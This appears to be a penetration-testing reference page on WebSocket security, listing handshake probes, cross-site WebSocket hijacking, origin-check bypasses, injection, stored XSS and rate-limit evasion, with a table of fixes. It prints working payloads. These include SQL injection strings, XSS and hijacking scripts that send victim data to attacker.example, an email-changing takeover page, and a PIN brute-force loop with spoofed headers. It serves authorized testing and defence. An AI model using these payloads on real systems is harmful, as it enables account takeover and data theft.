---
title: WebSockets — Reference
brand: Web<span>Sockets</span>
tagline: WebSocket security reference · the line behind the page
sub: One request that never ends. Everything a form can carry travels over it, and nothing that guards the forms is watching
---
A practical reference for testing applications that talk over **WebSockets**. Use only on
systems you are authorized to test.

# Workflow

```
1. Find the line: the page's scripts (new WebSocket, io(), signalR), the Network tab, a 101 or a 426.
2. Read a real conversation: what the page sends on open, the shape of a message, the types it uses.
3. Who gets in? The handshake without a cookie, with another Origin, with none, with null.
4. What does each message trust? Ids, rooms, names, roles, a type the page never sends.
5. Every field is input: the injections of HTTP, usually with no filter in front.
6. Who else reads what I send? A message shown on somebody's page is stored XSS.
7. Cookie as session and no Origin check: a page of mine speaks with the victim's session.
8. Limits: per connection, per address, or none. A socket is quick to reopen.
```

# The handshake, and talking {#talk}

A WebSocket starts as one HTTP request. Its headers are the only moment cookies, tokens and
origins are looked at; after the `101` there are only messages.

```
GET /ws HTTP/1.1
Host: target.example
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==      <- 16 random bytes in base64
Sec-WebSocket-Version: 13
Origin: https://target.example                    <- added by browsers, by nobody else
Cookie: session=...                               <- sent by the browser like on any request
```

| The answer | Meaning |
|---|---|
| `101 Switching Protocols` | In |
| `426 Upgrade Required`, or `400` mentioning upgrade | There is a socket there; the request was an ordinary one |
| `401` | A session is wanted at the handshake |
| `403` with my Origin, `101` without | The Origin is checked |
| `404` | Wrong path, or a namespace that does not exist |

```
# is there a socket on this path?
curl -s -i -H 'Connection: Upgrade' -H 'Upgrade: websocket' -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' http://target.example/ws | head -5

# where the page opens it, and what it says
curl -s http://target.example/app.js | grep -oE "new WebSocket\([^)]*\)|\.send\([^)]*\)|type: *'[a-z]+'" | sort -u
```

```
// the quickest client is the console of the browser, on a page of the site
w = new WebSocket('wss://target.example/ws'); w.onmessage = e => console.log(e.data)
w.send(JSON.stringify({type: 'hello'}))
```

| Tool | Notes |
|---|---|
| Browser, Network tab, the WS request, Messages | The real conversation, frame by frame |
| Burp, Caido | WebSockets history; messages can be edited, resent and intercepted |
| `websocat`, `wscat -c URL -H 'Cookie: …'` | From the terminal |
| A few lines of Python | When there is a loop to write |

Ask the server what it knows: an unknown type, `help`, `ping`, `list`, `subscribe`. Error
messages often name what is valid.

# Who can open it {#who}

```
# the same handshake four ways: as the page does it, without the cookie, from another site, from no site
wscat -c ws://target.example/ws -H 'Cookie: session=…' -o https://target.example
wscat -c ws://target.example/ws -o https://target.example
wscat -c ws://target.example/ws -H 'Cookie: session=…' -o https://attacker.example
wscat -c ws://target.example/ws -H 'Cookie: session=…'
```

| It opens | What that is |
|---|---|
| Without a cookie, and data arrives | No authentication on the socket: the page was the only guard |
| With another Origin | The Origin is not checked: hijacking, below |
| With `Origin: null` | A sandboxed frame will do |
| With an Origin that starts or ends like the real one | A sloppy comparison: a domain with the right name |
| Only with no Origin or the real one | Checked properly. From a terminal it changes nothing |

The page being behind a sign-in says nothing about the socket it uses. Rooms, channels and
topics are joined by name: try the ones the page of another role would join.

# Fields: other people's things and hidden actions {#fields}

```
{"type":"invoice","number":2206}          a number: walk its neighbours
{"type":"join","room":"staff"}            a room: the names other roles use
{"type":"history","user":"alice"}         a name that is not mine
{"type":"delete","id":7}                  an action the page never offers
```

Authorization has to be repeated on every message. It is usually done once, at the
handshake, or in the page.

# The message says who I am {#identity}

Look for anything in a message that states an identity or a right: `user`, `from`, `sender`,
`role`, `admin`, `paddle`, `tenant`. The page fills it in; the server should not need it.

```
{"type":"hello","role":"auctioneer"}
{"type":"chat","from":"support","text":"Your account is locked, reply with your password"}
{"type":"bid","paddle":17,"amount":900}
```

# Injection through a message {#injection}

Whatever a form could carry, a message can: SQL, NoSQL, commands, templates, paths. Filters
and WAF rules written for the pages rarely see inside a socket.

```
{"type":"search","q":"x' AND 1=1-- "}        a true condition and a false one: does the answer change?
{"type":"search","q":"x' AND 1=2-- "}
{"type":"search","q":"zzz' UNION SELECT 1, group_concat(sql), 3 FROM sqlite_master-- "}
{"type":"search","q":"zzz' UNION SELECT table_name, column_name, 3 FROM information_schema.columns-- "}
```

```
# sqlmap speaks WebSocket itself (needs the websocket-client module)
sqlmap -u 'ws://target.example/ws' --data '{"type":"search","q":"*"}' --batch
```

| A connection that | Often means |
|---|---|
| Closes with 1011, or drops (1006) after one message | The value reached code and broke it: probe that field |
| Stops answering | The type or the format is not what the server expects |
| Closes with 1008, 4401, 4403 | A policy or a session check |

Send the wrong type too: a number where text is expected, an array, an object, `null`, a
very long string, a field twice.

# A message somebody else reads {#xss}

A chat, a support desk, a moderation queue, a dashboard: what I send is drawn on another
person's page. The form on my side may escape or limit it; the socket takes what it is given.

```
{"type":"ask","text":"<img src=x onerror=\"navigator.sendBeacon('https://attacker.example/c', document.body.innerText)\">"}
```

Read the script of the page that shows the messages: `innerHTML`, `insertAdjacentHTML`,
`document.write`, a template without escaping. Cookies are often `HttpOnly`: take the page,
or act from it.

# Hijacking: my page, their session {#hijack}

A WebSocket is not covered by the same-origin policy or by CORS. Any page may open one to
any server, and the browser adds that server's cookies to the handshake. If the session is a
cookie and the server does not check `Origin`, a page of mine reads and writes as the
visitor (cross-site WebSocket hijacking, CSWSH).

```
<script>
const line = new WebSocket('wss://target.example/ws');
line.onopen = () => line.send(JSON.stringify({type: 'inbox'}));      // what the real page sends
line.onmessage = event => navigator.sendBeacon('https://attacker.example/c', event.data);
</script>
```

| My page is on | `SameSite=None; Secure` | No SameSite, `Lax`, `Strict` |
|---|---|---|
| Another site | Sent (Chromium; Firefox and Safari keep third-party cookies apart) | Not sent |
| The same site: a subdomain, another port | Sent | Sent |

A session carried in the address of the socket or in the first message, not in a cookie,
cannot be hijacked this way: the page of another site does not have it.

```
<!-- not reading: acting -->
<script>
const line = new WebSocket('wss://target.example/account');
line.onopen = () => line.send('{"action":"changeEmail","email":"me@attacker.example"}');
</script>
```

# When the Origin is checked {#origin}

| The check | What gets past it |
|---|---|
| `null` is allowed (desktop apps, files, "no origin") | `<iframe sandbox="allow-scripts" srcdoc="…">`: its pages have the origin `null` |
| Starts with the right name | `https://target.example.attacker.example` |
| Ends with the right name | `https://attackertarget.example` |
| Contains it | Either of the two |
| Any subdomain | An XSS or a takeover on one of them |
| `localhost` | A page served on the victim's own machine |

```
<iframe sandbox="allow-scripts" srcdoc="<script>
  const line = new WebSocket('wss://target.example/ws/phone');
  line.onopen = () => line.send(JSON.stringify({type: 'line'}));
  line.onmessage = e => parent.postMessage(e.data, '*');
</script>"></iframe>
<script>onmessage = e => navigator.sendBeacon('/c', e.data)</script>
```

The sandboxed frame cannot reach my server with its cookies or storage, so it hands the
message to the page around it.

# From inside: an XSS on the same site {#same-site}

With a `Lax` or `Strict` cookie and a proper Origin check, nothing from outside opens the
socket. A script running on the site itself does: the cookie travels, the origin is right,
and whatever the real page fetches first (a ticket, a token) the script can fetch too.

```
fetch('/till/ticket').then(r => r.json()).then(t => {
  const w = new WebSocket('wss://' + location.host + '/ws/till');
  w.onopen = () => w.send(JSON.stringify({type: 'ticket', ticket: t.ticket}));
  w.onmessage = e => navigator.sendBeacon('https://attacker.example/c', e.data);
});
```

Read the script of the real page to copy its conversation: static files are rarely behind
the sign-in that guards the page.

# Limits and locks {#limits}

| The limit counts | Way round |
|---|---|
| Per connection | Open a new one: a handshake costs milliseconds |
| Per address, read from `X-Forwarded-For`, `X-Real-IP`, `True-Client-IP` | Send the header in the handshake, a new value each time |
| Per account, on the web login only | The same login over the socket is often unlimited |
| Nothing | A four-digit code is ten thousand messages |

```
from ws import Line                     # any client will do
for pin in range(10000):
    line = Line('ws://target.example/ws', {'X-Forwarded-For': '10.%d.%d.%d' % (pin >> 16, pin >> 8 & 255, pin & 255)})
    answer = line.ask({'type': 'unlock', 'paddle': 41, 'pin': '%04d' % pin})
    line.close()
    if answer['type'] != 'error':
        print(pin, answer)
        break
```

One-time things (a coupon, a payment, a vote) sent on many connections at once are a race:
the check and the write are rarely one step.

# Reporting and fixing

| Finding | Fix |
|---|---|
| No session on the socket | Authenticate the handshake, and authorize every message |
| Ids, rooms and roles taken from the message | The server knows who is connected: use that, not what the message says |
| Injection | Messages are input: bound parameters, the same validation as the forms |
| Stored XSS | Escape when drawing (`textContent`); validate on the server, not in the form |
| Hijacking | Check `Origin` against an exact list, and keep the session cookie `Lax` or `Strict`; or carry the session in the first message |
| `null`, prefixes, substrings accepted as Origin | An exact comparison, and no `null` |
| Locks by header | Take the address from the socket, or from the proxy only when the proxy is the one who writes it |

In a report: the handshake, the messages sent and received, and for hijacking the page that
did it and what arrived at your server.
